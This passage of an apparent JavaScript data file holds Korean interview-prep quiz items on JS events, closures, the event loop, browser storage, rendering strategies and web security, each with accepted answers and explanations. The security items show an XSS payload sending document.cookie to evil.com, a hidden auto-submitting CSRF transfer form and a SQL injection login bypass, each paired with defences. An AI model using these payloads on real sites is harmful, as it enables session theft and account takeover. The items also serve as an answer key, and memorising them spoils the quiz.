    code: String.raw`window → document → html → body → div → button   (1단계: ( ? ) 단계)
                                          button   (2단계: 타깃 단계)
button → div → body → html → document → window   (3단계: 버블링 단계)

el.addEventListener('click', handler, { capture: true }); // 1단계에서 실행`,
    answers: ['캡처링', '캡쳐링', 'capturing', 'capture', '캡처', '이벤트 캡처링', 'event capturing'],
    explain: '캡처링은 최상위에서 타깃까지 내려가는 단계예요.\n면접 답변: 이벤트는 window에서 타깃까지 내려가는 캡처링, 타깃 단계, 다시 위로 올라가는 버블링 순서로 전파됩니다.',
  },
  {
    id: 'web-delegation', topic: 'JS · 이벤트', prompt: TERM,
    code: String.raw`// li가 1000개라도 리스너는 ul에 하나만!
document.querySelector('#todo-list').addEventListener('click', (e) => {
  const item = e.target.closest('li');
  if (!item) return;
  toggleDone(item.dataset.id);
});

버블링을 이용해 자식 요소마다 리스너를 다는 대신 공통 부모에 하나만 달아 처리하는 기법.
나중에 동적으로 추가되는 li에도 자동으로 적용된다.`,
    answers: ['이벤트 위임', '위임', 'event delegation', 'delegation', '이벤트위임'],
    explain: '이벤트 위임은 리스너 수를 줄여 메모리를 아끼고, 동적으로 추가된 요소도 따로 등록할 필요가 없어요. e.target(실제 클릭된 요소)과 e.currentTarget(리스너가 달린 요소)을 구분해야 해요.\n면접 답변: 이벤트 위임은 버블링을 이용해 여러 자식 요소의 이벤트를 공통 부모 하나에서 처리하는 기법입니다. 리스너 수가 줄어 메모리 효율이 좋고 동적으로 추가되는 요소에도 자동으로 적용됩니다.',
  },
  {
    id: 'web-stop-propagation', topic: 'JS · 이벤트', prompt: '다음 요구사항에 맞는 Event 객체의 메서드 이름을 쓰시오.',
    code: String.raw`<div class="card" onclick="openDetail()">
  <button class="like">좋아요</button>
</div>

likeBtn.addEventListener('click', (e) => {
  e.( ? )();   // 좋아요 버튼 클릭이 부모 .card 로 전파되어 상세 페이지가 열리지 않게
  like();
});

(참고: 링크 이동·폼 제출 같은 "기본 동작"을 막는 것은 preventDefault 이다)`,
    answers: ['stopPropagation', 'stopPropagation()', 'e.stopPropagation()', 'e.stopPropagation'],
    explain: 'stopPropagation은 전파 중단, preventDefault는 브라우저 기본 동작 취소로 서로 다른 역할이에요.\n면접 답변: stopPropagation은 이벤트가 부모 요소로 전파되는 것을 막고, preventDefault는 링크 이동이나 폼 제출 같은 기본 동작을 막습니다. 둘은 독립적이라 필요하면 함께 호출합니다.',
  },

  // ---------------- JS 핵심 ----------------
  {
    id: 'web-closure-term', topic: 'JS · 클로저', prompt: TERM,
    code: String.raw`function makeCounter() {
  let count = 0;           // 외부에서 직접 접근 불가
  return function () {
    count++;
    return count;
  };
}
const next = makeCounter();
next(); next();            // makeCounter 실행은 끝났지만 count는 살아 있다

함수가 자신이 선언될 때의 렉시컬 환경(외부 변수)을 기억해서,
외부 함수가 종료된 후에도 그 변수에 접근할 수 있는 것.`,
    answers: ['클로저', 'closure', '클로져'],
    explain: '클로저는 함수 + 그 함수가 선언된 렉시컬 환경의 조합이에요. 정보 은닉, 상태 유지(카운터, 메모이제이션), 이벤트 핸들러 등에 쓰여요.\n면접 답변: 클로저는 함수가 선언될 당시의 렉시컬 환경을 기억해, 외부 함수 실행이 끝난 뒤에도 그 변수에 접근할 수 있는 함수입니다. private 변수처럼 상태를 은닉하고 유지할 때 사용하며, 불필요하게 참조를 붙잡으면 메모리 누수가 생길 수 있습니다.',
  },
  {
    id: 'web-closure-output', topic: 'JS · 클로저', prompt: OUTPUT,
    code: String.raw`function counter() {
  let c = 0;
  return () => ++c;
}
const a = counter();
const b = counter();
a();
a();
console.log(a(), b());`,
    answers: ['3 1'],
    explain: 'counter()를 호출할 때마다 새로운 렉시컬 환경(c)이 만들어져요. a는 자기 c를 3까지 올리고, b는 별도의 c라 1이에요.\n면접 답변: 클로저는 호출될 때마다 독립된 렉시컬 환경을 가지므로 a와 b는 서로 다른 c를 참조합니다. 그래서 a는 세 번째 호출로 3, b는 첫 호출로 1을 반환합니다.',
  },
  {
    id: 'web-var-loop', topic: 'JS · 스코프', prompt: OUTPUT,
    code: String.raw`for (var i = 0; i < 3; i++) {
  setTimeout(() => console.log(i), 0);
}`,
    answers: ['3 3 3'],
    explain: 'var는 함수 스코프라 i가 하나만 존재하고, setTimeout 콜백은 반복문이 끝난 뒤(i = 3) 실행돼요. let으로 바꾸면 반복마다 새 바인딩이 생겨 0 1 2가 출력돼요.\n면접 답변: var는 블록 스코프가 아니라 반복문 전체가 하나의 i를 공유하고, 콜백은 루프가 끝난 뒤 실행되므로 3이 세 번 출력됩니다. let을 쓰면 반복마다 새로운 i가 생성되어 0, 1, 2가 출력됩니다.',
  },
  {
    id: 'web-hoisting-output', topic: 'JS · 호이스팅', prompt: OUTPUT,
    code: String.raw`console.log(x);
var x = 5;
console.log(x);
hello();
function hello() { console.log('hi'); }`,
    answers: ['undefined 5 hi'],
    explain: 'var 선언은 끌어올려져 undefined로 초기화되고(할당은 제자리), 함수 선언문은 함수 전체가 끌어올려져 선언 전에 호출할 수 있어요.\n면접 답변: 호이스팅은 선언이 스코프 최상단으로 끌어올려진 것처럼 동작하는 현상입니다. var는 선언과 동시에 undefined로 초기화되고, 함수 선언문은 함수 객체 전체가 미리 생성되므로 선언 전에 호출할 수 있습니다.',
  },
  {
    id: 'web-tdz-term', topic: 'JS · 호이스팅', prompt: TERM,
    code: String.raw`{
  // ↓ 이 구간에서 name에 접근하면 ReferenceError
  console.log(name);
  let name = 'kim';
}

let, const도 호이스팅은 되지만 선언문에 도달해 초기화되기 전까지
변수에 접근할 수 없는 구간이 존재한다. 이 구간의 이름은?`,
    answers: ['TDZ', 'Temporal Dead Zone', '일시적 사각지대', '일시적 사각 지대', '임시 사각지대', '시간상 사각지대', '일시적 데드존'],
    explain: 'var는 선언+초기화(undefined)가 함께 호이스팅되지만, let/const는 선언만 되고 초기화는 실제 선언문에서 일어나요. 그 사이가 TDZ예요.\n면접 답변: TDZ는 let과 const가 스코프에 진입한 뒤 실제 선언문에서 초기화되기 전까지 접근할 수 없는 구간입니다. 이 구간에서 접근하면 ReferenceError가 발생해, var처럼 undefined가 조용히 쓰이는 실수를 막아 줍니다.',
  },
  {
    id: 'web-tdz-output', topic: 'JS · 호이스팅', prompt: '다음 코드에서 출력되는 에러 이름(e.name)을 쓰시오.',
    code: String.raw`try {
  console.log(n);
  let n = 1;
} catch (e) {
  console.log(e.name);
}`,
    answers: ['ReferenceError'],
    explain: 'n은 TDZ 안에서 접근되었으므로 ReferenceError(Cannot access \'n\' before initialization)가 발생해요. var였다면 undefined가 출력됐을 거예요.\n면접 답변: let으로 선언한 변수를 초기화 전에 참조하면 TDZ 때문에 ReferenceError가 발생합니다.',
  },
  {
    id: 'web-const-output', topic: 'JS · var/let/const', prompt: OUTPUT,
    code: String.raw`const arr = [1];
arr.push(2);
console.log(arr.length);
try {
  arr = [3];
} catch (e) {
  console.log(e.name);
}`,
    answers: ['2 TypeError'],
    explain: 'const는 "재할당"을 막을 뿐 객체 내부 변경(push)은 막지 않아요. arr = [3] 재할당은 TypeError(Assignment to constant variable)예요. 내부까지 막으려면 Object.freeze를 써요.\n면접 답변: const는 변수의 재할당을 금지할 뿐 참조하는 객체의 불변성을 보장하지 않습니다. 그래서 배열에 push는 가능하지만 새 배열을 대입하면 TypeError가 발생합니다.',
  },
  {
    id: 'web-this-arrow', topic: 'JS · this', prompt: OUTPUT,
    code: String.raw`'use strict';
const o = {
  v: 10,
  normal() {
    return [1].map(function () { return this && this.v; })[0];
  },
  arrow() {
    return [1].map(() => this.v)[0];
  },
};
console.log(o.normal(), o.arrow());`,
    answers: ['undefined 10'],
    explain: '일반 function 콜백은 그냥 함수로 호출되므로 this가 undefined(strict)라 this && this.v는 undefined예요. 화살표 함수는 자신의 this가 없고 바깥(arrow 메서드의 this = o)을 그대로 써서 10이에요.\n면접 답변: 일반 함수의 this는 호출 방식에 따라 동적으로 결정되고, 화살표 함수는 자신만의 this 없이 선언된 위치의 상위 스코프 this를 렉시컬하게 사용합니다. 그래서 콜백 안에서 바깥 객체의 this를 쓰고 싶을 때 화살표 함수를 사용합니다.\n꼬리 질문: this를 명시적으로 바인딩하는 방법은? (call, apply, bind)',
  },
  {
    id: 'web-equality-output', topic: 'JS · 비교 연산자', prompt: OUTPUT,
    code: String.raw`console.log(0 == '0', 0 === '0', null == undefined, null === undefined);`,
    answers: ['true false true false'],
    explain: '==는 타입이 다르면 형 변환 후 비교(0 == \'0\' → true), ===는 타입까지 비교해요. null == undefined는 특별히 true, === 비교는 타입이 달라 false예요.\n면접 답변: ==는 암묵적 타입 변환 후 값을 비교하고, ===는 타입과 값을 모두 비교합니다. 예측하기 어려운 형 변환 버그를 피하기 위해 실무에서는 ===를 사용합니다.',
  },
  {
    id: 'web-typeof-output', topic: 'JS · 타입', prompt: OUTPUT,
    code: String.raw`console.log(typeof null, typeof undefined, typeof function () {});`,
    answers: ['object undefined function'],
    explain: 'typeof null이 "object"인 것은 JS 초기 구현의 유명한 버그가 호환성 때문에 남은 거예요. 함수는 객체지만 typeof는 "function"을 반환해요.\n면접 답변: typeof null은 역사적인 버그로 object를 반환하므로 null 체크는 === null로 해야 합니다. 함수는 호출 가능한 객체라 typeof가 function을 반환합니다.',
  },

  // ---------------- 이벤트 루프 ----------------
  {
    id: 'web-event-loop-1', topic: 'JS · 이벤트 루프', prompt: OUTPUT,
    code: String.raw`console.log('A');
setTimeout(() => console.log('B'), 0);
Promise.resolve().then(() => console.log('C'));
console.log('D');`,
    answers: ['A D C B'],
    explain: '동기 코드(A, D)가 먼저 실행되고, 콜 스택이 비면 마이크로태스크 큐(Promise.then: C)를 모두 비운 뒤 매크로태스크 큐(setTimeout: B)를 처리해요.\n면접 답변: 이벤트 루프는 콜 스택이 비면 마이크로태스크 큐를 먼저 전부 처리하고 그다음 매크로태스크를 하나씩 처리합니다. 그래서 setTimeout 0보다 Promise.then 콜백이 먼저 실행됩니다.',
  },
  {
    id: 'web-event-loop-2', topic: 'JS · 이벤트 루프', prompt: OUTPUT,
    code: String.raw`setTimeout(() => console.log(1));
Promise.resolve()
  .then(() => {
    console.log(2);
    setTimeout(() => console.log(3));
  })
  .then(() => console.log(4));
console.log(5);`,
    answers: ['5 2 4 1 3'],
    explain: '동기 5 → 마이크로태스크 2(이때 setTimeout 3이 매크로 큐 뒤에 등록) → 이어진 then의 4 → 매크로태스크 1 → 3 순서예요. 마이크로태스크 처리 중 새로 생긴 마이크로태스크(4)도 같은 턴에 모두 처리돼요.\n면접 답변: 마이크로태스크 큐는 비워질 때까지 계속 처리되므로 then 체인의 2와 4가 먼저 출력되고, 매크로태스크는 등록된 순서대로 1, 3이 출력됩니다.',
  },
  {
    id: 'web-async-await-output', topic: 'JS · async/await', prompt: OUTPUT,
    code: String.raw`async function f() {
  console.log(1);
  await null;
  console.log(2);
}
console.log(3);
f();
console.log(4);`,
    answers: ['3 1 4 2'],
    explain: 'async 함수는 첫 await 전까지는 동기적으로 실행돼요(1). await를 만나면 나머지(2)가 마이크로태스크로 미뤄지고 호출한 쪽으로 돌아가 4를 출력한 뒤, 콜 스택이 비면 2가 실행돼요.\n면접 답변: async 함수는 await를 만나기 전까지 동기적으로 실행되고, await 이후 코드는 Promise의 then처럼 마이크로태스크로 예약됩니다. 그래서 3, 1, 4가 먼저 출력되고 마지막에 2가 출력됩니다.',
  },
  {
    id: 'web-async-return-output', topic: 'JS · async/await', prompt: OUTPUT,
    code: String.raw`async function f() {
  return 1;
}
const r = f();
console.log(r instanceof Promise);
r.then((v) => console.log(v));
console.log('end');`,
    answers: ['true end 1'],
    explain: 'async 함수는 항상 Promise를 반환해요(return 1 → Promise.resolve(1)). then 콜백은 마이크로태스크라 동기 코드 end 뒤에 실행돼요.\n면접 답변: async 함수는 반환값을 자동으로 Promise로 감싸므로 r은 Promise입니다. then 콜백은 비동기로 실행되므로 end가 먼저 출력되고 1이 나중에 출력됩니다.',
  },
  {
    id: 'web-microtask-term', topic: 'JS · 이벤트 루프', prompt: '다음 빈칸에 공통으로 들어갈 큐의 이름을 쓰시오. (매크로태스크 큐와 구분되는 큐)',
    code: String.raw`- Promise.then / catch / finally 콜백
- await 이후의 코드
- queueMicrotask(), MutationObserver 콜백

위 콜백들은 ( ? ) 큐에 들어가며,
이벤트 루프는 setTimeout 같은 (매크로)태스크 하나를 처리할 때마다
이 큐를 "완전히 빌 때까지" 먼저 처리한다.`,
    answers: ['마이크로태스크', '마이크로태스크 큐', '마이크로 태스크', '마이크로 태스크 큐', 'microtask', 'microtask queue', 'micro task', 'job queue', '잡 큐'],
    explain: '태스크(매크로) 큐: setTimeout, setInterval, I/O, 이벤트 콜백. 마이크로태스크 큐: Promise 콜백, queueMicrotask. 마이크로태스크가 우선이에요.\n면접 답변: Promise 콜백은 마이크로태스크 큐에 들어가고, 이벤트 루프는 태스크 하나를 처리한 뒤 마이크로태스크 큐를 모두 비운 다음에 다음 태스크로 넘어갑니다. 그래서 Promise 콜백이 setTimeout 콜백보다 먼저 실행됩니다.',
  },
  {
    id: 'web-promise-all', topic: 'JS · Promise', prompt: '빈칸에 들어갈 Promise 정적 메서드 이름을 쓰시오.',
    code: String.raw`const [user, orders, coupons] = await Promise.( ? )([
  fetchUser(id),
  fetchOrders(id),
  fetchCoupons(id),
]);

- 세 요청을 동시에(병렬로) 보내고, 모두 성공하면 결과를 배열로 받는다.
- 하나라도 실패(reject)하면 즉시 전체가 reject 된다.
(실패해도 나머지 결과를 모두 받고 싶다면 allSettled를 쓴다)`,
    answers: ['all', 'Promise.all', 'Promise.all()', 'all()'],
    explain: 'all: 전부 성공해야 성공(하나 실패 시 즉시 실패), allSettled: 성공/실패 상관없이 모두 기다림, race: 가장 먼저 끝난 것, any: 가장 먼저 성공한 것.\n면접 답변: Promise.all은 여러 비동기 작업을 병렬로 실행해 모두 성공하면 결과 배열을 반환하고, 하나라도 실패하면 즉시 reject됩니다. 독립적인 API 호출을 await로 하나씩 기다리는 것보다 전체 대기 시간을 줄일 수 있습니다.',
  },

  // ---------------- 저장소 / 렌더링 전략 ----------------
  {
    id: 'web-session-storage', topic: 'Browser · 저장소', prompt: '다음 특징을 가진 Web Storage를 쓰시오.',
    code: String.raw`- key-value 문자열 형태로 브라우저에 저장한다 (약 5MB).
- 같은 출처라도 "탭(창)마다" 따로 저장된다.
- 탭이나 창을 닫으면 데이터가 삭제된다.
- 서버로 자동 전송되지 않는다.
예) 여러 단계 회원가입 폼의 임시 입력값 보관`,
    answers: ['sessionStorage', 'session storage', '세션 스토리지', '세션스토리지'],
    explain: 'localStorage: 직접 지우기 전까지 영구 보관, 같은 출처의 모든 탭 공유. sessionStorage: 탭 단위, 탭 닫으면 삭제. Cookie: 약 4KB, 만료 설정 가능, 요청마다 서버로 자동 전송.\n면접 답변: sessionStorage는 탭 단위로 유지되어 탭을 닫으면 삭제되고, localStorage는 직접 삭제하기 전까지 영구 보관되며 같은 출처의 탭끼리 공유됩니다. 쿠키는 용량이 작고 매 요청마다 서버로 전송된다는 점이 다릅니다.',
  },
  {
    id: 'web-cookie-auto-send', topic: 'Browser · 저장소', prompt: 'localStorage, sessionStorage, 쿠키 중 다음 설명에 해당하는 것을 쓰시오.',
    code: String.raw`- 용량이 약 4KB로 작다.
- Expires / Max-Age 로 만료 시간을 정할 수 있다.
- 해당 도메인으로 HTTP 요청을 보낼 때마다 브라우저가 자동으로 요청 헤더에 실어 보낸다.
- 서버가 Set-Cookie 응답 헤더로 생성할 수 있다.`,
    answers: ['쿠키', 'cookie', 'cookies'],
    explain: 'Web Storage(localStorage/sessionStorage)는 JS로만 접근하고 서버로 자동 전송되지 않아요. 쿠키는 매 요청에 자동 포함돼 인증에 쓰이지만 그만큼 CSRF에 주의해야 해요.\n면접 답변: 쿠키는 4KB 정도의 작은 데이터를 저장하고 요청마다 자동으로 서버에 전송되어 세션 ID 같은 인증 정보 저장에 사용됩니다. Web Storage는 더 크지만 서버로 자동 전송되지 않습니다.',
  },
  {
    id: 'web-ssr', topic: 'Web · 렌더링 전략', prompt: 'CSR과 SSR 중 다음 설명에 해당하는 렌더링 방식을 쓰시오.',
    code: String.raw`- 서버가 데이터를 채운 완성된 HTML을 만들어 응답한다.
- 첫 화면이 빨리 보이고(FCP), 검색 엔진 크롤러가 내용을 바로 읽을 수 있어 SEO에 유리하다.
- 페이지 이동마다 서버가 렌더링하므로 서버 부하가 늘 수 있다.
- 예) JSP, Thymeleaf, Next.js의 getServerSideProps`,
    answers: ['SSR', 'Server Side Rendering', 'Server-Side Rendering', '서버 사이드 렌더링', '서버사이드 렌더링', '서버 사이드 랜더링'],
    explain: 'CSR은 빈 HTML + JS 번들을 받아 브라우저에서 화면을 그려요(초기 로딩 느림, SEO 불리, 이후 전환 빠름). SSR은 서버에서 HTML을 완성해 보내요.\n면접 답변: SSR은 서버에서 완성된 HTML을 내려주므로 초기 로딩과 SEO에 유리하고, CSR은 브라우저가 JS로 화면을 그려 초기 로딩은 느리지만 이후 페이지 전환이 빠릅니다. Next.js처럼 첫 페이지는 SSR, 이후는 CSR로 동작하는 방식으로 장점을 결합하기도 합니다.\n꼬리 질문: SSR 후 JS가 HTML에 이벤트를 연결하는 과정은? (하이드레이션)',
  },
  {
    id: 'web-spa', topic: 'Web · 렌더링 전략', prompt: TERM,
    code: String.raw`- 최초에 HTML 페이지 하나와 JS 번들을 받는다.
- 이후 메뉴를 이동해도 새 HTML 문서를 요청하지 않고,
  필요한 데이터만 API(JSON)로 받아 JS가 화면 일부를 다시 그린다.
- 페이지 깜빡임 없이 앱처럼 동작한다.
- React, Vue로 만든 웹 애플리케이션이 대표적이다.`,
    answers: ['SPA', 'Single Page Application', '싱글 페이지 애플리케이션', '싱글페이지 애플리케이션', '단일 페이지 애플리케이션', '싱글 페이지 어플리케이션'],
    explain: 'SPA는 주로 CSR로 동작하고, 여러 페이지를 서버에서 각각 받는 방식은 MPA(Multi Page Application)예요.\n면접 답변: SPA는 하나의 HTML 문서에서 JS로 화면을 동적으로 갱신하는 애플리케이션으로, 페이지 전환 시 전체를 새로 받지 않아 사용자 경험이 부드럽습니다. 대신 초기 번들 크기가 크고 SEO를 위해 SSR이나 프리렌더링을 함께 고려해야 합니다.',
  },
  {
    id: 'web-hydration', topic: 'Web · 렌더링 전략', prompt: TERM,
    code: String.raw`1) 서버가 렌더링한 HTML이 먼저 도착해 화면은 보이지만 버튼을 눌러도 반응이 없다.
2) 이후 JS 번들이 로드되면 React가 이미 있는 HTML에
   이벤트 핸들러와 상태를 연결해 상호작용 가능한 상태로 만든다.

2)의 과정을 무엇이라 하는가?`,
    answers: ['하이드레이션', 'hydration', 'hydrate', '수화', '하이드레이트'],
    explain: '하이드레이션은 정적인 HTML(마른 상태)에 JS(물)를 부어 살아나게 한다는 비유예요.\n면접 답변: 하이드레이션은 SSR로 받은 정적 HTML에 클라이언트 JS가 이벤트 리스너와 상태를 연결해 인터랙티브하게 만드는 과정입니다. 서버와 클라이언트 렌더 결과가 다르면 hydration mismatch 오류가 발생합니다.',
  },
  {
    id: 'web-virtual-dom', topic: 'Web · React', prompt: TERM,
    code: String.raw`상태가 바뀔 때마다 실제 DOM을 바로 고치지 않고,
1) 메모리에 있는 가벼운 JS 객체 형태의 DOM 사본에 먼저 새 화면을 그린다.
2) 이전 사본과 비교(diff)해서 바뀐 부분만 찾는다.
3) 바뀐 부분만 실제 DOM에 한 번에 반영한다.

1)의 "메모리 위 DOM 사본"을 무엇이라 하는가?`,
    answers: ['가상 DOM', '가상돔', '가상 돔', 'Virtual DOM', 'VirtualDOM', 'VDOM', '버추얼 DOM', '버추얼 돔'],
    explain: '이전/새 가상 DOM을 비교해 최소 변경만 반영하는 과정을 재조정(Reconciliation)이라 해요.\n면접 답변: 가상 DOM은 실제 DOM을 추상화한 JS 객체로, 상태 변경 시 새 가상 DOM을 만들어 이전 것과 비교한 뒤 바뀐 부분만 실제 DOM에 반영합니다. 잦은 DOM 조작으로 인한 리플로우를 줄이고 개발자가 선언적으로 UI를 작성할 수 있게 해 줍니다.\n꼬리 질문: 리스트 렌더링 시 key가 필요한 이유는? (diff에서 항목을 정확히 식별해 불필요한 재생성을 막기 위해)',
  },
];

const security = [
  {
    id: 'sec-xss', topic: 'Security · XSS', prompt: '다음 공격 기법의 이름을 쓰시오.',
    code: String.raw`게시판 글 내용에 아래 문자열을 저장했다.

<script>fetch('https://evil.com/?c=' + document.cookie)</script>

서버가 이를 이스케이프하지 않고 그대로 HTML에 출력하는 바람에,
글을 열어 본 다른 사용자의 브라우저에서 스크립트가 실행되어 쿠키가 탈취되었다.`,
    answers: ['XSS', 'Cross Site Scripting', 'Cross-Site Scripting', '크로스 사이트 스크립팅', '크로스사이트 스크립팅', 'Stored XSS', '저장형 XSS', '스토어드 XSS'],
    explain: 'XSS는 공격자의 스크립트가 피해자 브라우저에서 실행되는 공격이에요. DB에 저장되면 Stored, URL 파라미터로 즉시 반사되면 Reflected, 클라이언트 JS에서 생기면 DOM-based XSS예요.\n면접 답변: XSS는 악성 스크립트를 웹 페이지에 삽입해 다른 사용자의 브라우저에서 실행시키는 공격입니다. 출력 시 HTML 이스케이프, innerHTML 대신 textContent 사용, CSP 적용, 쿠키에 HttpOnly 설정으로 방어합니다.',
  },
  {
    id: 'sec-csrf', topic: 'Security · CSRF', prompt: '다음 공격 기법의 이름을 쓰시오.',
    code: String.raw`은행 사이트(bank.com)에 로그인된 상태로 공격자의 블로그에 방문했더니,
블로그에 숨겨진 아래 폼이 자동으로 제출되었다.

<form action="https://bank.com/transfer" method="POST">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="1000000">
</form>
<script>document.forms[0].submit()</script>

브라우저가 bank.com 쿠키를 자동으로 실어 보내서, 사용자 의도와 무관하게 송금이 처리되었다.`,
    answers: ['CSRF', 'XSRF', 'Cross Site Request Forgery', 'Cross-Site Request Forgery', '사이트 간 요청 위조', '크로스 사이트 요청 위조', '크로스사이트 요청 위조', '씨서프'],
    explain: 'CSRF는 인증된 사용자의 브라우저가 자동으로 쿠키를 보내는 점을 악용해 원치 않는 요청을 보내게 하는 공격이에요. XSS는 스크립트 실행, CSRF는 요청 위조예요.\n면접 답변: CSRF는 로그인된 사용자가 모르는 사이에 공격자가 만든 요청을 보내게 해 사용자 권한으로 작업을 수행하는 공격입니다. CSRF 토큰 검증, 쿠키의 SameSite 속성, Referer/Origin 검사로 방어합니다.\n꼬리 질문: JWT를 Authorization 헤더로 보내면 CSRF에 안전한 이유는? (브라우저가 헤더를 자동으로 붙이지 않기 때문)',
  },
  {
    id: 'sec-samesite', topic: 'Security · 쿠키', prompt: '빈칸에 들어갈 쿠키 속성 이름을 쓰시오.',
    code: String.raw`Set-Cookie: SESSION=ab12cd; Path=/; Secure; HttpOnly; ( ? )=Lax

- Strict : 다른 사이트에서 시작된 요청에는 쿠키를 절대 보내지 않는다.
- Lax    : 다른 사이트에서 링크로 이동(GET 탐색)할 때만 보낸다. (최신 브라우저 기본값)
- None   : 항상 보낸다. (Secure 필수)

이 속성은 주로 CSRF 공격을 완화하는 데 쓰인다.`,
    answers: ['SameSite', 'same-site', 'same site', '세임사이트'],
    explain: 'SameSite는 크로스 사이트 요청에 쿠키를 보낼지 결정해 CSRF를 완화해요.\n면접 답변: SameSite 속성은 다른 사이트에서 발생한 요청에 쿠키를 포함할지를 제어합니다. Strict나 Lax로 설정하면 외부 사이트의 POST 요청에 세션 쿠키가 붙지 않아 CSRF를 크게 줄일 수 있습니다.',
  },
  {
    id: 'sec-httponly', topic: 'Security · 쿠키', prompt: '다음 요구사항을 만족하는 쿠키 속성을 쓰시오.',
    code: String.raw`Set-Cookie: JSESSIONID=8F2A...; Secure; ( ? )

요구사항: XSS 공격으로 악성 스크립트가 실행되더라도
document.cookie 로 세션 쿠키 값을 읽어 갈 수 없게 하고 싶다.
(HTTP 요청에는 정상적으로 포함되어야 한다)`,
    answers: ['HttpOnly', 'Http-Only', 'Http Only', 'httponly'],
    explain: 'HttpOnly: JS에서 접근 불가. Secure: HTTPS에서만 전송. SameSite: 크로스 사이트 전송 제어.\n면접 답변: HttpOnly 속성을 설정하면 JavaScript에서 document.cookie로 쿠키에 접근할 수 없어, XSS가 발생해도 세션 쿠키 탈취를 막을 수 있습니다. Secure와 함께 쓰면 HTTPS로만 전송되도록 할 수 있습니다.',
  },
  {
    id: 'sec-csp', topic: 'Security · XSS 방어', prompt: '다음 응답 헤더가 나타내는 보안 정책의 이름을 쓰시오.',
    code: String.raw`Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.trusted.com; object-src 'none'

- 브라우저에게 "이 페이지는 위 출처의 스크립트만 실행하라"고 지시한다.
- 인라인 <script> 와 허용되지 않은 외부 스크립트는 차단된다.`,
    answers: ['CSP', 'Content Security Policy', 'Content-Security-Policy', '콘텐츠 보안 정책', '컨텐츠 보안 정책'],
    explain: 'CSP는 XSS가 발생해도 허용되지 않은 출처의 스크립트를 브라우저가 실행하지 않게 하는 2차 방어선이에요.\n면접 답변: CSP는 리소스를 불러올 수 있는 출처를 헤더로 지정해 브라우저가 그 외의 스크립트 실행을 차단하게 하는 정책입니다. 입력 검증과 출력 이스케이프에 더해 XSS 피해를 줄이는 추가 방어 수단입니다.',
  },
  {
    id: 'sec-sqli', topic: 'Security · SQL Injection', prompt: '다음 코드에 존재하는 취약점(공격 기법)의 이름을 쓰시오.',
    code: String.raw`String sql = "SELECT * FROM users WHERE id = '" + id + "' AND pw = '" + pw + "'";

// 공격자가 로그인 폼 id 칸에 아래 값을 입력
//   admin' --
// 실행되는 SQL:
//   SELECT * FROM users WHERE id = 'admin' --' AND pw = '...'
// → 비밀번호 검사가 주석 처리되어 admin으로 로그인 성공`,
    answers: ['SQL Injection', 'SQL 인젝션', 'SQL인젝션', 'SQLi', 'SQL 삽입', 'SQL 주입', 'SQL 삽입 공격', 'SQL injection 공격'],
    explain: '사용자 입력을 SQL 문자열에 직접 이어 붙이면 입력이 쿼리 구조를 바꿀 수 있어요.\n면접 답변: SQL Injection은 입력값에 SQL 구문을 넣어 의도하지 않은 쿼리를 실행시키는 공격입니다. PreparedStatement로 파라미터를 바인딩하거나 JPA, MyBatis의 #{} 같은 바인딩 방식을 사용해 입력을 데이터로만 취급하게 해서 막습니다.',
  },
  {
    id: 'sec-prepared-statement', topic: 'Security · SQL Injection', prompt: 'SQL Injection을 막기 위해 빈칸에 들어갈 JDBC 인터페이스 이름을 쓰시오.',
    code: String.raw`String sql = "SELECT * FROM users WHERE id = ? AND pw = ?";
( ? ) ps = conn.prepareStatement(sql);
ps.setString(1, id);
ps.setString(2, pw);
ResultSet rs = ps.executeQuery();

쿼리 구조를 미리 컴파일해 두고, 입력값은 "?" 자리에 데이터로만 바인딩한다.`,
    answers: ['PreparedStatement'],
    explain: 'Statement는 문자열을 그대로 실행하지만 PreparedStatement는 SQL 구조를 먼저 확정하고 값을 바인딩해서 입력이 쿼리 구조를 바꿀 수 없어요. MyBatis에서는 문자열을 그대로 치환하는 달러 기호 방식 대신 #{} 바인딩을 써야 같은 효과가 있어요.\n면접 답변: PreparedStatement는 SQL을 미리 컴파일하고 파라미터를 바인딩하므로 입력값이 SQL 문법으로 해석되지 않아 SQL Injection을 방지합니다. 같은 쿼리를 재사용할 때 성능상 이점도 있습니다.',
  },
  {
    id: 'sec-oauth-auth-server', topic: 'Security · OAuth 2.0', prompt: 'OAuth 2.0의 네 가지 역할 중 빈칸에 해당하는 역할의 이름을 쓰시오.',
    code: String.raw`"카카오로 로그인" 버튼이 있는 우리 쇼핑몰 서비스 예시

- Resource Owner     : 카카오 계정을 가진 사용자
- Client             : 우리 쇼핑몰 서비스
- ( ? )              : 사용자를 로그인·동의시키고 Access Token을 발급하는 카카오 인증 서버
- Resource Server    : Access Token을 받고 사용자 프로필 API를 제공하는 카카오 API 서버`,
    answers: ['Authorization Server', '인가 서버', '권한 서버', '인증 서버', '권한 부여 서버', 'Auth Server', 'Authorization 서버'],
    explain: 'OAuth 2.0 역할: Resource Owner(사용자), Client(우리 앱), Authorization Server(토큰 발급), Resource Server(보호된 API).\n면접 답변: OAuth 2.0에서 Authorization Server는 사용자 인증과 동의를 거쳐 Client에게 Authorization Code와 Access Token을 발급하는 서버입니다. Client는 받은 토큰으로 Resource Server의 API를 호출하며, 사용자의 비밀번호를 직접 받지 않는다는 것이 핵심입니다.\n꼬리 질문: Authorization Code Grant에서 code를 바로 토큰으로 주지 않는 이유는? (토큰이 브라우저 URL에 노출되지 않게 서버 간 통신으로 교환하기 위해)',
  },
  {
    id: 'sec-oauth-resource-owner', topic: 'Security · OAuth 2.0', prompt: 'OAuth 2.0에서 보호된 자원(프로필, 사진 등)의 소유자로서 Client에게 접근 권한을 "동의"해 주는 주체를 무엇이라 하는지 쓰시오.',
    code: String.raw`[구글 로그인 동의 화면]
"Photo Print 앱이 다음 권한을 요청합니다:
  - 내 Google 포토 사진 보기
  [취소]  [허용]"

[허용] 버튼을 누르는 사람(구글 계정 주인)의 역할 이름은?`,
    answers: ['Resource Owner', 'ResourceOwner', '리소스 오너', '리소스 소유자', '자원 소유자', '사용자'],
    explain: 'Resource Owner는 보통 최종 사용자예요. 이 사람이 Client에게 권한을 위임(동의)하면 Authorization Server가 토큰을 발급해요.\n면접 답변: Resource Owner는 보호된 자원의 소유자인 사용자로, Client가 자신의 자원에 접근하는 것을 동의하는 주체입니다. OAuth는 이 사용자가 비밀번호를 넘기지 않고도 제한된 권한만 위임할 수 있게 해 줍니다.',
  },
  {
    id: 'sec-hash', topic: 'Security · 암호화', prompt: '비밀번호를 DB에 저장할 때 사용해야 하는 방식은 "해시"와 "암호화" 중 무엇인지 쓰시오.',
    code: String.raw`요구사항
